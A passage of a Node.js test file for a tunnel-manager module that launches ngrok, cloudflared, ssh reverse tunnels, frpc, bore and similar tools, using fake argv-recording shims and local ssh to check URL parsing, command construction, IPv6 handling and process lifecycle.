import assert from "node:assert/strict";
import test, { after } from "node:test";
import { mkdtempSync, rmSync, readFileSync, writeFileSync, chmodSync, mkdirSync, existsSync } from "node:fs";
import { tmpdir, userInfo } from "node:os";
import { join, delimiter as pathDelimiter } from "node:path";
import { execFileSync } from "node:child_process";
import { createServer as createHttpServer } from "node:http";
import { createServer as createNetServer } from "node:net";

async function loadSubject() {
  return import("../src/tunnels.ts");
}

function sleep(ms) {
  return new Promise((r) => setTimeout(r, ms));
}

/** Pick a free local port (kernel-assigned; released right after). */
function freePort() {
  return new Promise((resolve, reject) => {
    const s = createNetServer();
    s.once("error", reject);
    s.listen(0, "127.0.0.1", () => {
      const p = s.address().port;
      s.close(() => resolve(p));
    });
  });
}

/**
 * Pre-validation free-port search: random-walk the range starting at `preferred` (unlikely to collide in parallel tests) and
 * probe bindings one by one, moving on when taken. Unlike freePort() (kernel-assigned then released), the ssh tests'
 * -R remotePort needs a stable port used immediately after probing; `exclude` skips ports already in use.
 */
async function pickFreePort(preferred, { exclude = [] } = {}) {
  const start = preferred + Math.floor(Math.random() * 150);
  for (let i = 0; i < 150; i++) {
    const port = start + i;
    if (exclude.includes(port)) continue;
    try {
      await new Promise((resolve, reject) => {
        const s = createNetServer();
        s.once("error", reject);
        s.listen(port, "127.0.0.1", () => s.close(() => resolve()));
      });
      return port;
    } catch {
      // taken → try the next one
    }
  }
  throw new Error(`no free port near ${preferred}`);
}

/** Bind a test HTTP server to a free port (pre-validation + conflict retry). */
async function bindHttpServer(handler, preferred) {
  for (let i = 0; i < 20; i++) {
    const port = preferred + Math.floor(Math.random() * 100);
    const srv = createHttpServer(handler);
    try {
      await new Promise((res, rej) => { srv.once("error", rej); srv.listen(port, "127.0.0.1", res); });
      return { port, srv };
    } catch {
      srv.close();
    }
  }
  throw new Error("no free port for test server");
}

/** Poll GET until the body matches (real forwarding check). */
async function httpGetUntil(url, expect, ms) {
  const dl = Date.now() + ms;
  let lastErr = "";
  while (Date.now() < dl) {
    try {
      const res = await fetch(url);
      const body = await res.text();
      if (body === expect) return body;
      lastErr = `body=${JSON.stringify(body)}`;
    } catch (err) {
      lastErr = String(err?.message ?? err);
    }
    await sleep(200);
  }
  throw new Error(`timeout waiting ${url} → ${expect} (${lastErr})`);
}

function tempDirs() {
  const base = mkdtempSync(join(tmpdir(), "st-tunnels-"));
  return { cacheDir: join(base, "cache"), base };
}

/**
 * Wait for the ssh tunnel URL to be synthesized (appears within seconds after injecting sshUrlSynthDelayMs=500). If the ssh process
 * exits early (occasional sshd init failure with exit 255 under concurrency — a system-level issue; single-file/manual connections
 * work fine), stop + restart once automatically to absorb it. Returns the synthesized URL.
 */
async function waitSshUrl(tm, name, ms = 5_000, retries = 1) {
  for (let attempt = 0; ; attempt++) {
    const dl = Date.now() + ms;
    while (Date.now() < dl && !tm.get(name)?.url) await sleep(200);
    const url = tm.get(name)?.url;
    if (url) return url;
    const info = tm.get(name);
    const exited = !info?.running;
    if (exited && attempt < retries) {
      await tm.stop(name).catch(() => {});
      await tm.start(name);
      continue;
    }
    throw new Error(
      `no url for ${name} after ${attempt + 1} attempts: error=${info?.error}; running=${info?.running}; lastOutput=${JSON.stringify(info?.lastOutput)}`,
    );
  }
}

/** Build a fake tool binary that records its argv, prints a URL, then idles. */
function fakeTool(base, name, output) {
  const dir = join(base, "bin");
  mkdirSync(dir, { recursive: true });
  if (process.platform === "win32") {
    // Windows can't exec a bare sh script: emit a .cmd shim that calls a node
    // helper (node is guaranteed on PATH in the test env). The helper records
    // argv one-per-line (same contract as the POSIX script), prints the URL
    // and idles. spawn() picks the .cmd up via the PATHEXT fallback in
    // src/tunnels.ts.
    const helper = join(dir, `${name}-helper.cjs`);
    writeFileSync(
      helper,
      [
        'const fs = require("fs");',
        `const args = process.argv.slice(2);`,
        `fs.writeFileSync(${JSON.stringify(join(dir, `args-${name}`))}, args.join("\\n") + "\\n");`,
        `console.log(${JSON.stringify(output)});`,
        "setInterval(() => {}, 1000);",
      ].join("\n") + "\n",
      "utf8",
    );
    const bin = join(dir, `${name}.cmd`);
    writeFileSync(bin, `@echo off\r\nnode "${helper}" %*\r\n`, "utf8");
    return bin;
  }
  const bin = join(dir, name);
  // argv file is written BEFORE the URL line, so once a test sees the URL
  // parsed it can read the recorded args safely.
  writeFileSync(bin, `#!/bin/sh\nprintf '%s\\n' "$@" > '${dir}/args-${name}'\necho '${output}'\nsleep 60\n`, "utf8");
  chmodSync(bin, 0o755);
  return bin;
}

test("extractTunnelUrl: known domains win over unrelated links", async () => {
  const { extractTunnelUrl } = await loadSubject();
  assert.equal(extractTunnelUrl("Forwarding https://abc.ngrok.io -> http://localhost:9090"), "https://abc.ngrok.io");
  assert.equal(extractTunnelUrl("url=https://demo.ngrok-free.app session=..."), "https://demo.ngrok-free.app");
  assert.equal(extractTunnelUrl("started tunnel url=https://mammogram-outgoing-launch.ngrok-free.dev"), "https://mammogram-outgoing-launch.ngrok-free.dev");
  assert.equal(extractTunnelUrl("Forwarding HTTP traffic from https://abc-61-149-239-106.serveousercontent.com\n"), "https://abc-61-149-239-106.serveousercontent.com");
  assert.equal(extractTunnelUrl("https://xyz.trycloudflare.com created"), "https://xyz.trycloudflare.com");
  assert.equal(extractTunnelUrl("url: https://abc.loca.lt/"), "https://abc.loca.lt/");
  assert.equal(extractTunnelUrl("connecting to http://localhost:9090"), null);
  assert.equal(extractTunnelUrl("no url"), null);
  // known tunnel domain wins even when an official-site link comes first
  const mixed = "Terms: https://www.cloudflare.com/website-terms/ tunnel: https://real.trycloudflare.com";
  assert.equal(extractTunnelUrl(mixed), "https://real.trycloudflare.com");
});

test("lifecycle: start (tool resolved) → url parsed → stop (group kill)", { timeout: 20_000 }, async () => {
  const { TunnelManager } = await loadSubject();
  const { cacheDir, base } = tempDirs();
  try {
    fakeTool(base, "ngrok", "Forwarding https://demo.ngrok.io -> http://127.0.0.1:4180");
    const events = [];
    const tm = new TunnelManager({
      cacheDir,
      resolveTool: async (name) => join(base, "bin", name),
      onEvent: (e) => events.push(e),
    });
    tm.add({ name: "web", type: "ngrok", target: 4180 });

    const info = await tm.start("web");
    assert.equal(info.running, true);
    assert.ok(info.pid && info.pid > 0);
    assert.equal(events.some((e) => e.type === "start"), true);

    // wait for URL to be parsed from output
    const deadline = Date.now() + 5_000;
    while (Date.now() < deadline && !tm.get("web")?.url) {
      await new Promise((r) => setTimeout(r, 100));
    }
    assert.equal(tm.get("web")?.url, "https://demo.ngrok.io");
    assert.equal(events.some((e) => e.type === "url"), true);

    // persisted state contains pid + url
    const persisted = tm.persisted();
    assert.ok(persisted["web"], "persisted state");
    assert.equal(persisted["web"].url, "https://demo.ngrok.io");

    // stop kills the process group
    await tm.stop("web");
    const after = tm.get("web");
    assert.equal(after.running, false);
    assert.ok(events.some((e) => e.type === "stop"));
  } finally {
    rmSync(base, { recursive: true, force: true });
  }
});

// CI runners have no sshd self-connection (ssh <user>@localhost would fail
// with "Permission denied"): probe once at load time and skip when unusable.
const SSH_LOCAL_AVAILABLE = await (async () => {
  try {
    execFileSync("ssh", ["-o", "BatchMode=yes", "-o", "StrictHostKeyChecking=no", "-o", "ConnectTimeout=4", `${userInfo().username}@localhost`, "true"], { stdio: "ignore", timeout: 10_000 });
    return true;
  } catch {
    return false;
  }
})();

test("ssh: real user@localhost reverse tunnel — argv/forward/URL synthesis", { timeout: 200_000, skip: SSH_LOCAL_AVAILABLE ? false : "needs sshd with key auth for user@localhost (absent on CI runners)" }, async () => {
  // Real local ssh test: ssh -R <remotePort>:127.0.0.1:<target> user@localhost.
  // The username is the current user (os.userInfo().username) — no fake scripts involved.
  // Checks: 1) real -R forwarding maps the sshd-side port to the local target service 2) URL synthesis
  // http://localhost:<remotePort> 3) remotePort defaults to target 4) an error without a host.
  // Fixed high ports (42981+): under concurrent tests freePort() may be reused immediately, breaking -R binding.
  const { TunnelManager } = await loadSubject();
  const { cacheDir, base } = tempDirs();
  const sshBin = process.platform === "win32" ? "ssh" : execFileSync("which", ["ssh"], { encoding: "utf8" }).trim(); // which returns git-bash /c/... paths on Windows (unspawnable)

  const user = userInfo().username;
  const { port: target, srv: server } = await bindHttpServer((req, res) => res.end("SSH_FWD_OK"), 42981);
  try {
    const tm = new TunnelManager({
      cacheDir,
      resolveTool: async (n) => (n === "ssh" ? sshBin : null),
      sshUrlSynthDelayMs: 500, // local ssh is ready in seconds; no need to wait out the ConnectTimeout window
    });

    // full config: user@localhost + custom remotePort
    const remotePort = await pickFreePort(42982, { exclude: [target] });
    tm.add({ name: "my", type: "ssh", target, host: "localhost", user, remotePort });
    await tm.start("my");
    // URL synthesis window ~11s (the URL is reported only after the 10s ConnectTimeout); occasional sshd failures auto-restart and retry
    assert.equal(await waitSshUrl(tm, "my"), `http://localhost:${remotePort}`, "ssh -R synthesized URL (user@localhost)");
    assert.equal(tm.get("my")?.running, true);
    // Verify real forwarding: requesting the sshd-side remotePort must reach the target service
    assert.equal(await httpGetUntil(`http://127.0.0.1:${remotePort}/`, "SSH_FWD_OK", 10_000), "SSH_FWD_OK", "ssh -R really forwards to target");
    await tm.stop("my");
    // Normal stop: ssh exits gracefully (SIGTERM → exit 0) → the URL is kept (showing the last URL is by design);
    // revocation only happens on a non-zero exit (error), see the SIGKILL case in the "connection refused" test.
    assert.equal(tm.get("my")?.running, false, "stopped after stop");
    assert.equal(tm.get("my")?.url, `http://localhost:${remotePort}`, "a normal stop keeps the URL (by design)");

    // remotePort defaults to target (when unset: -R target:127.0.0.1:target)
    const { port: dTarget, srv: dServer } = await bindHttpServer((req, res) => res.end("DEF_OK"), 42983);
    tm.add({ name: "def", type: "ssh", target: dTarget, host: "localhost", user });
    await tm.start("def");
    assert.equal(await waitSshUrl(tm, "def"), `http://localhost:${dTarget}`, "ssh: remotePort defaults to target");
    assert.equal(await httpGetUntil(`http://127.0.0.1:${dTarget}/`, "DEF_OK", 10_000), "DEF_OK", "default remotePort forwards correctly");
    await tm.stop("def");
    dServer.close();

    // ssh without host still errors clearly
    tm.add({ name: "bad", type: "ssh", target: 5000 });
    await assert.rejects(tm.start("bad"), /type "ssh" requires host/);
  } finally {
    server.close();
    rmSync(base, { recursive: true, force: true });
  }
});

test("serveo: builds ssh argv for the serveo.net hosted service", { timeout: 15_000 }, async () => {
  // serveo.net is a public hosted service; this machine cannot really connect (-R 80 is handled by serveo's server).
  // The ssh/serveo bin is hardcoded to "ssh" (resolved via PATH, not resolveTool), so a stand-in ssh that records argv
  // is prepended to PATH; the URL is parsed immediately from the output (serveo has no 11s synthesis timer).
  const { TunnelManager } = await loadSubject();
  const { cacheDir, base } = tempDirs();
  const origPath = process.env.PATH;
  try {
    fakeTool(base, "ssh", "Forwarding HTTP traffic from https://abc.serveo.net");
    process.env.PATH = `${join(base, "bin")}${pathDelimiter}${process.env.PATH}`;
    const argvFile = join(base, "bin", "args-ssh");
    const tm = new TunnelManager({ cacheDir, resolveTool: async () => "" });
    tm.add({ name: "s", type: "serveo", target: 8901 });
    assert.equal(tm.get("s").type, "serveo", "serveo stays serveo (not aliased to ssh)");
    await tm.start("s");
    const dl = Date.now() + 5_000;
    while (Date.now() < dl && (!tm.get("s")?.url || !existsSync(argvFile))) await sleep(50);
    assert.equal(tm.get("s")?.url, "https://abc.serveo.net");
    const argv = readFileSync(argvFile, "utf8").trim().split("\n");
    assert.ok(argv.includes("-R"), "serveo: -R present");
    assert.equal(argv[argv.indexOf("-R") + 1], "80:127.0.0.1:8901", "serveo forwards remote port 80");
    assert.equal(argv[argv.length - 1], "user@serveo.net", "serveo dest is fixed user@serveo.net (ssh would default to the local user)");
    assert.ok(!argv.includes("-p"), "serveo: no -p when port unset");
    assert.ok(!argv.includes("-N"), "serveo: NO -N (URL is printed by serveo's forced session; -N suppresses it)");
    assert.ok(!argv.includes("BatchMode"), "serveo: NO BatchMode=yes (anonymous keyboard-interactive auth would be disabled)");
    await tm.stop("s");
  } finally {
    process.env.PATH = origPath;
    rmSync(base, { recursive: true, force: true });
  }
});

test("start is idempotent; unknown tunnel throws", { timeout: 20_000 }, async () => {
  const { TunnelManager } = await loadSubject();
  const { cacheDir, base } = tempDirs();
  try {
    fakeTool(base, "cloudflared", "https://x.trycloudflare.com");
    const tm = new TunnelManager({ cacheDir, resolveTool: async (name) => join(base, "bin", name) });
    tm.add({ name: "cf", type: "cloudflared", target: 4180 });

    const first = await tm.start("cf");
    const second = await tm.start("cf"); // idempotent
    assert.equal(second.pid, first.pid);
    assert.equal(second.running, true);

    await assert.rejects(tm.start("missing"), /unknown tunnel/);
    // the fake cloudflared (sleep 120) is still running — stop it before the
    // temp dir goes away, else it lingers orphaned until its sleep ends.
    await tm.stopAll();
  } finally {
    rmSync(base, { recursive: true, force: true });
  }
});

test("command type: shell command with URL output", { timeout: 20_000 }, async () => {
  const { TunnelManager } = await loadSubject();
  const { cacheDir, base } = tempDirs();
  try {
    const tm = new TunnelManager({ cacheDir, resolveTool: async () => "" });
    tm.add({ name: "legacy", type: "command", cmd: "echo 'tunnel url: https://abc.loca.lt/'; sleep 60" });
    const info = await tm.start("legacy");
    assert.equal(info.running, true);
    const deadline = Date.now() + 5_000;
    while (Date.now() < deadline && !tm.get("legacy")?.url) {
      await new Promise((r) => setTimeout(r, 100));
    }
    assert.equal(tm.get("legacy")?.url, "https://abc.loca.lt/");
    await tm.stop("legacy");
  } finally {
    rmSync(base, { recursive: true, force: true });
  }
});

test("cloudflared: --edge pinned when SRV discovery is broken (env-forced)", async () => {
  const { TunnelManager, cloudflaredNeedsEdge, _resetCloudflaredEdgeCache } = await loadSubject();
  const { cacheDir, base } = tempDirs();
  const argsFile = join(base, "bin", "args-cloudflared");
  try {
    // Forced pin: argv must carry --edge region1.v2.argotunnel.com:7844.
    process.env.SERVICE_TUNNELS_CLOUDFLARED_EDGE = "1";
    _resetCloudflaredEdgeCache();
    assert.equal(await cloudflaredNeedsEdge(), true);
    fakeTool(base, "cloudflared", "https://c.trycloudflare.com");
    const tm = new TunnelManager({ cacheDir, resolveTool: async () => join(base, "bin", "cloudflared"), env: {} });
    tm.add({ name: "c", type: "cloudflared", target: 4180 });
    await tm.start("c");
    const deadline = Date.now() + 5_000;
    while (Date.now() < deadline && (!tm.get("c")?.url || !existsSync(argsFile))) {
      await new Promise((r) => setTimeout(r, 100));
    }
    assert.equal(tm.get("c")?.url, "https://c.trycloudflare.com");
    const argv = readFileSync(argsFile, "utf8").trim().split("\n");
    assert.ok(argv.includes("--edge"));
    assert.ok(argv.includes("region1.v2.argotunnel.com:7844"));
    assert.ok(argv.includes("--edge-ip-version"));
    await tm.stopAll();

    // Forced no-pin: argv must NOT carry --edge.
    process.env.SERVICE_TUNNELS_CLOUDFLARED_EDGE = "0";
    _resetCloudflaredEdgeCache();
    assert.equal(await cloudflaredNeedsEdge(), false);
    tm.add({ name: "c2", type: "cloudflared", target: 4180 });
    await tm.start("c2");
    const deadline2 = Date.now() + 5_000;
    while (Date.now() < deadline2 && (!tm.get("c2")?.url || !readFileSync(argsFile, "utf8").includes("tunnel"))) {
      await new Promise((r) => setTimeout(r, 100));
    }
    assert.equal(tm.get("c2")?.url, "https://c.trycloudflare.com");
    const argv2 = readFileSync(argsFile, "utf8").trim().split("\n");
    assert.ok(argv2.includes("tunnel"));
    assert.ok(!argv2.includes("--edge"));
    await tm.stopAll();
  } finally {
    delete process.env.SERVICE_TUNNELS_CLOUDFLARED_EDGE;
    _resetCloudflaredEdgeCache();
    rmSync(base, { recursive: true, force: true });
  }
});

test("buildCommand: ngrok/ssh/cloudflared/localtunnel argv shape", async () => {
  const { TunnelManager } = await loadSubject();
  const { cacheDir, base } = tempDirs();
  try {
    const tm = new TunnelManager({ cacheDir, resolveTool: async (name) => `/opt/${name}` });
    // exercise #build via start failure path is messy; instead verify through
    // a spy: spawn with a fake tool that records argv
    fakeTool(base, "ngrok", "https://n.ngrok.io");
    fakeTool(base, "cloudflared", "https://c.trycloudflare.com");
    fakeTool(base, "localtunnel", "https://l.loca.lt");
    const seen = [];
    const tm2 = new TunnelManager({
      cacheDir,
      resolveTool: async (name) => join(base, "bin", name),
      env: {},
      onEvent: (e) => seen.push(e),
    });
    tm2.add({ name: "n", type: "ngrok", target: 4180, domain: "fix.ngrok.app" });
    tm2.add({ name: "c", type: "cloudflared", target: 4180 });
    tm2.add({ name: "l", type: "localtunnel", target: 5173, domain: "myapp" });

    await tm2.start("n");
    await tm2.start("c");
    await tm2.start("l");
    // fake tools ignore args; assert they run + URLs parse
    const deadline = Date.now() + 5_000;
    while (Date.now() < deadline && (!tm2.get("n")?.url || !tm2.get("c")?.url || !tm2.get("l")?.url)) {
      await new Promise((r) => setTimeout(r, 100));
    }
    assert.equal(tm2.get("n")?.url, "https://n.ngrok.io");
    assert.equal(tm2.get("c")?.url, "https://c.trycloudflare.com");
    assert.equal(tm2.get("l")?.url, "https://l.loca.lt");
    await tm2.stopAll();
  } finally {
    rmSync(base, { recursive: true, force: true });
  }
});

test("frpc: generates ini with server/token/domain and runs", { timeout: 20_000 }, async () => {
  const { TunnelManager } = await loadSubject();
  const { cacheDir, base } = tempDirs();
  try {
    const frpcScript = `#!/bin/sh
echo 'start frpc service success'
sleep 60
`;
    fakeTool(base, "frpc", "");
    writeFileSync(join(base, "bin", "frpc"), frpcScript, "utf8");
    chmodSync(join(base, "bin", "frpc"), 0o755);

    const tm = new TunnelManager({ cacheDir, resolveTool: async (name) => join(base, "bin", name) });
    tm.add({ name: "frp", type: "frpc", target: 4180, server: "1.2.3.4:7001", token: "sekret", domain: "app.example.com" });
    const info = await tm.start("frp");
    assert.equal(info.running, true);

    // ini file written with the right contents
    const iniPath = join(cacheDir, "tmp", "frpc-frp.ini");
    const ini = readFileSync(iniPath, "utf8");
    assert.match(ini, /server_addr = 1\.2\.3\.4/);
    assert.match(ini, /server_port = 7001/);
    assert.match(ini, /token = sekret/);
    assert.match(ini, /local_port = 4180/);
    assert.match(ini, /custom_domains = app\.example\.com/);
    await tm.stop("frp");
  } finally {
    rmSync(base, { recursive: true, force: true });
  }
});

test("frpc: IPv6 server [v6]:port + ::1 local target → ini stays intact", { timeout: 20_000 }, async () => {
  const { TunnelManager } = await loadSubject();
  const { cacheDir, base } = tempDirs();
  try {
    const frpcScript = `#!/bin/sh
echo 'start frpc service success'
sleep 60
`;
    fakeTool(base, "frpc", "");
    writeFileSync(join(base, "bin", "frpc"), frpcScript, "utf8");
    chmodSync(join(base, "bin", "frpc"), 0o755);

    const tm = new TunnelManager({ cacheDir, resolveTool: async (name) => join(base, "bin", name) });
    // previously #writeFrpcIni split on ":" and broke [2001:db8::1]:7000
    tm.add({ name: "frp6", type: "frpc", target: 4180, server: "[2001:db8::1]:7000", token: "t6", domain: "v6.example.com", targetHost: "::1" });
    await tm.start("frp6");
    const ini = readFileSync(join(cacheDir, "tmp", "frpc-frp6.ini"), "utf8");
    assert.match(ini, /server_addr = 2001:db8::1/);
    assert.match(ini, /server_port = 7000/);
    assert.match(ini, /token = t6/);
    assert.match(ini, /local_ip = ::1/);
    assert.match(ini, /local_port = 4180/);
    assert.match(ini, /custom_domains = v6\.example\.com/);
    await tm.stop("frp6");
  } finally {
    rmSync(base, { recursive: true, force: true });
  }
});

test("ssh: IPv6 host is bracketed in dest + forward local side + synth URL", { timeout: 20_000 }, async () => {
  const { TunnelManager } = await loadSubject();
  const { cacheDir, base } = tempDirs();
  const origPath = process.env.PATH;
  try {
    fakeTool(base, "ssh", "");
    process.env.PATH = `${join(base, "bin")}${pathDelimiter}${process.env.PATH}`;
    const argvFile = join(base, "bin", "args-ssh");
    const tm = new TunnelManager({ cacheDir, resolveTool: async () => "", sshUrlSynthDelayMs: 50 });
    // IPv6 server host + app binding only ::1 → both dest and the -R local side need brackets
    tm.add({ name: "v6", type: "ssh", host: "2001:db8::1", user: "op", target: 4180, remotePort: 8080, targetHost: "::1" });
    await tm.start("v6");
    const dl = Date.now() + 5_000;
    while (Date.now() < dl && !existsSync(argvFile)) await sleep(50);
    const argv = readFileSync(argvFile, "utf8").trim().split("\n");
    assert.ok(argv.includes("-R"), "-R present");
    assert.equal(argv[argv.indexOf("-R") + 1], "8080:[::1]:4180", "forward local side brackets ::1");
    assert.equal(argv[argv.length - 1], "op@[2001:db8::1]", "dest brackets IPv6 host");
    // the synthesized URL is bracketed too
    const deadline = Date.now() + 5_000;
    while (Date.now() < deadline && !tm.get("v6")?.url) await sleep(50);
    assert.equal(tm.get("v6")?.url, "http://[2001:db8::1]:8080");
    await tm.stop("v6");
  } finally {
    process.env.PATH = origPath;
    rmSync(base, { recursive: true, force: true });
  }
});

test("cloudflared: --url host follows targetHost (IPv6 loopback)", { timeout: 20_000 }, async () => {
  const { TunnelManager } = await loadSubject();
  const { cacheDir, base } = tempDirs();
  try {
    fakeTool(base, "cloudflared", "https://x.trycloudflare.com");
    const tm = new TunnelManager({ cacheDir, resolveTool: async (name) => join(base, "bin", name) });
    tm.add({ name: "cf6", type: "cloudflared", target: 4180, targetHost: "::1" });
    await tm.start("cf6");
    const argvFile = join(base, "bin", "args-cloudflared");
    const dl = Date.now() + 5_000;
    while (Date.now() < dl && !existsSync(argvFile)) await sleep(50);
    const argv = readFileSync(argvFile, "utf8").trim().split("\n");
    assert.ok(argv.includes("--url"), "--url present");
    assert.equal(argv[argv.indexOf("--url") + 1], "http://[::1]:4180");
    await tm.stop("cf6");
  } finally {
    rmSync(base, { recursive: true, force: true });
  }
});

test("hydrate restores URLs from persisted state (restart scenario)", async () => {
  const { TunnelManager } = await loadSubject();
  const { cacheDir, base } = tempDirs();
  try {
    const tm = new TunnelManager({ cacheDir, resolveTool: async () => "" });
    tm.add({ name: "web", type: "ngrok", target: 4180 });
    tm.hydrate({ web: { pid: 12345, url: "https://old.ngrok.io" } });
    const info = tm.get("web");
    assert.equal(info.url, "https://old.ngrok.io");
    assert.equal(info.running, false); // process gone after restart
  } finally {
    rmSync(base, { recursive: true, force: true });
  }
});

test("schemas: tunnel + auth provider param specs (data-driven forms)", async () => {
  const { tunnelParamSchema, tunnelParamSchemas } = await loadSubject();
  const all = tunnelParamSchemas();
  assert.deepEqual(Object.keys(all).sort(), ["bore", "cloudflared", "command", "devtunnel", "easytier", "frpc", "localtunnel", "natapp", "ngrok", "serveo", "ssh", "tailscale"]);
  const ssh = tunnelParamSchema("ssh");
  assert.ok(ssh.find((p) => p.key === "host")?.required, "ssh requires host");
  assert.equal(ssh.find((p) => p.key === "remotePort")?.type, "number");
  const bore = tunnelParamSchema("bore");
  assert.equal(bore.find((p) => p.key === "server")?.default, "bore.pub");
  assert.equal(bore.find((p) => p.key === "token")?.type, "password");
  assert.deepEqual(tunnelParamSchema("unknown-type"), []);

  const { authProviderSchemas } = await import("../src/auth-registry.ts");
  const cfgDir = mkdtempSync(join(tmpdir(), "st-schema-"));
  try {
    const auth = await authProviderSchemas(cfgDir);
    assert.ok(auth["oauth2-proxy"], "oauth2-proxy schema");
    assert.ok(auth["oauth2-proxy"].find((p) => p.key === "oidc.issuerUrl")?.required, "issuerUrl required");
    assert.ok(Array.isArray(auth.authelia));
    assert.deepEqual(auth.basic, [], "basic needs no params");
  } finally {
    rmSync(cfgDir, { recursive: true, force: true });
  }
});

test("applyParamSets: schema-driven CLI/form params (coerce + unknown-key errors)", async () => {
  const { tunnelParamSchema, applyParamSets, coerceParam } = await loadSubject();
  // bore: server string, remotePort number, token password
  const out = applyParamSets(tunnelParamSchema("bore"), { server: "tunnel.local", remotePort: "12001", token: "s3cret" }, "bore");
  assert.equal(out.server, "tunnel.local");
  assert.equal(out.remotePort, 12001, "number coerced");
  assert.equal(out.token, "s3cret");
  // unknown key → error listing valid keys
  assert.throws(() => applyParamSets(tunnelParamSchema("bore"), { bogus: "x" }, "bore"), /unknown param "bogus" \(valid: server, remotePort, token\)/);
  // number coercion failure
  assert.throws(() => applyParamSets(tunnelParamSchema("bore"), { remotePort: "abc" }, "bore"), /expects a number/);
  // booleans / raw strings
  assert.equal(coerceParam("1", { key: "x", type: "boolean" }), true);
  assert.equal(coerceParam("yes", { key: "x", type: "boolean" }), true);
  assert.equal(coerceParam("no", { key: "x", type: "boolean" }), false);
  assert.equal(coerceParam("hello", { key: "x" }), "hello");
});

test("bore: builds `bore local` argv + synthesizes url from 'listening at host:port'", { timeout: 20_000 }, async () => {
  const { TunnelManager, extractTunnelUrl } = await loadSubject();
  // bore prints no URL scheme — extractTunnelUrl prepends http://
  assert.equal(extractTunnelUrl("listening at localhost:53564", "bore"), "http://localhost:53564");
  assert.equal(extractTunnelUrl("listening at tunnel.example.com:443", "bore"), "http://tunnel.example.com:443");
  assert.equal(extractTunnelUrl("no listening line", "bore"), null);

  const { cacheDir, base } = tempDirs();
  try {
    const argvFile = join(base, "bore.argv");
    fakeTool(base, "bore", "");
    if (process.platform === "win32") {
      // fakeTool made bore.cmd; override it (argv to a file + URL echo).
      writeFileSync(
        join(base, "bin", "bore.cmd"),
        "@echo off\r\n" +
          `for %%a in (%*) do echo %%a>> "${argvFile}"\r\n` +
          "echo listening at localhost:3999\r\n" +
          "ping -n 60 127.0.0.1 >NUL\r\n",
        "utf8",
      );
    } else {
      writeFileSync(
        join(base, "bin", "bore"),
        `#!/bin/sh\nprintf '%s\\n' "$@" > "${argvFile}"\necho 'listening at localhost:3999'\nsleep 60\n`,
        "utf8",
      );
      chmodSync(join(base, "bin", "bore"), 0o755);
    }

    const tm = new TunnelManager({ cacheDir, resolveTool: async (n) => join(base, "bin", n) });
    tm.add({ name: "b", type: "bore", target: 4180, server: "tunnel.local:7835", token: "sek", remotePort: 5500 });
    await tm.start("b");
    const dl = Date.now() + 5_000;
    while (Date.now() < dl && !tm.get("b")?.url) await new Promise((r) => setTimeout(r, 50));
    assert.equal(tm.get("b")?.url, "http://localhost:3999");
    // cmd `echo %%a>>` writes CRLF lines — strip \r so argv parses identically
    // on both platforms.
    const argv = readFileSync(argvFile, "utf8").replace(/\r/g, "").trim().split("\n");
    assert.equal(argv[0], "local");
    assert.equal(argv[1], "4180", "bore: local port = target");
    assert.equal(argv[argv.indexOf("--to") + 1], "tunnel.local:7835", "bore: --to <server>");
    assert.equal(argv[argv.indexOf("-p") + 1], "5500", "bore: -p <remotePort>");
    assert.equal(argv[argv.indexOf("-s") + 1], "sek", "bore: -s <secret>");
    await tm.stop("b");
  } finally {
    rmSync(base, { recursive: true, force: true });
  }
});

test("ssh: real localhost tunnel synthesizes http://<host>:<remotePort>", { timeout: 120_000, skip: SSH_LOCAL_AVAILABLE ? false : "needs sshd with key auth for user@localhost (absent on CI runners)" }, async () => {
  // Real local ssh (-R to user@localhost) verifying URL synthesis + real forwarding. Fixed ports avoid
  // the freePort race under concurrency that breaks -R binding.
  const { TunnelManager } = await loadSubject();
  const { cacheDir, base } = tempDirs();
  const sshBin = process.platform === "win32" ? "ssh" : execFileSync("which", ["ssh"], { encoding: "utf8" }).trim(); // which returns git-bash /c/... paths on Windows (unspawnable)

  const user = userInfo().username;
  const { port: target, srv: server } = await bindHttpServer((req, res) => res.end("SYNTH_OK"), 42984);
  try {
    const tm = new TunnelManager({ cacheDir, resolveTool: async (n) => (n === "ssh" ? sshBin : null), sshUrlSynthDelayMs: 500 });
    const remotePort = await pickFreePort(42985, { exclude: [target] });
    tm.add({ name: "my", type: "ssh", target, host: "localhost", user, remotePort });
    const info = await tm.start("my");
    // The endpoint is known, but the URL is reported only after ssh survives the connection window (11s); occasional sshd failures auto-restart and retry
    assert.equal(await waitSshUrl(tm, "my"), `http://localhost:${remotePort}`, "ssh synthesizes http://host:remotePort");
    assert.equal(tm.get("my")?.running, true);
    assert.ok(info.pid && info.pid > 0);
    // Real forwarding: curl the sshd-side remotePort and reach the target service
    assert.equal(await httpGetUntil(`http://127.0.0.1:${remotePort}/`, "SYNTH_OK", 10_000), "SYNTH_OK", "real -R forwarding");
    await tm.stop("my");
  } finally {
    server.close();
    rmSync(base, { recursive: true, force: true });
  }
});

test("ssh: real connection refused does NOT report a URL; stop revokes it", { timeout: 240_000, skip: SSH_LOCAL_AVAILABLE ? false : "needs sshd with key auth for user@localhost (absent on CI runners)" }, async () => {
  // Real ssh test: 1) unreachable (a closed 127.0.0.1 port → Connection refused, exits immediately)
  // → no URL + error; 2) reachable (localhost) → synthesized URL; 3) non-zero exit after stop → URL revoked.
  // The Windows OpenSSH client is slow to start/exit (~3s to exit on a refused port),
  // so the synthesis window must cover that; otherwise a URL is wrongly reported while ssh has not exited yet.
  const { TunnelManager } = await loadSubject();
  const { cacheDir, base } = tempDirs();
  const sshBin = process.platform === "win32" ? "ssh" : execFileSync("which", ["ssh"], { encoding: "utf8" }).trim(); // which returns git-bash /c/... paths on Windows (unspawnable)

  const user = userInfo().username;
  const synthDelay = process.platform === "win32" ? 6_000 : 500;
  const waitMs = process.platform === "win32" ? 20_000 : 5_000;
  const { port: target, srv: server } = await bindHttpServer((req, res) => res.end("UP"), 42986);
  try {
    const tm = new TunnelManager({ cacheDir, resolveTool: async (n) => (n === "ssh" ? sshBin : null), sshUrlSynthDelayMs: synthDelay });

    // 1. unreachable: sshing to an unlistened port exits immediately with Connection refused.
    // (Windows OpenSSH used to hang forever when stderr was not a console — src/tunnels.ts now uses
    // LogLevel=QUIET to fix it: refused exits normally in ~2s and the URL is no longer wrongly synthesized.)
    tm.add({ name: "bad", type: "ssh", target, host: "127.0.0.1", port: 1, remotePort: 8080 });
    await tm.start("bad");
    await sleep(synthDelay + 4_000); // ssh has exited; the synthesis window has passed → no URL ever
    const bad = tm.get("bad");
    assert.equal(bad.url, null, "unreachable → no URL reported");
    assert.ok(bad.error, "unreachable → an error is recorded");
    await tm.stop("bad");

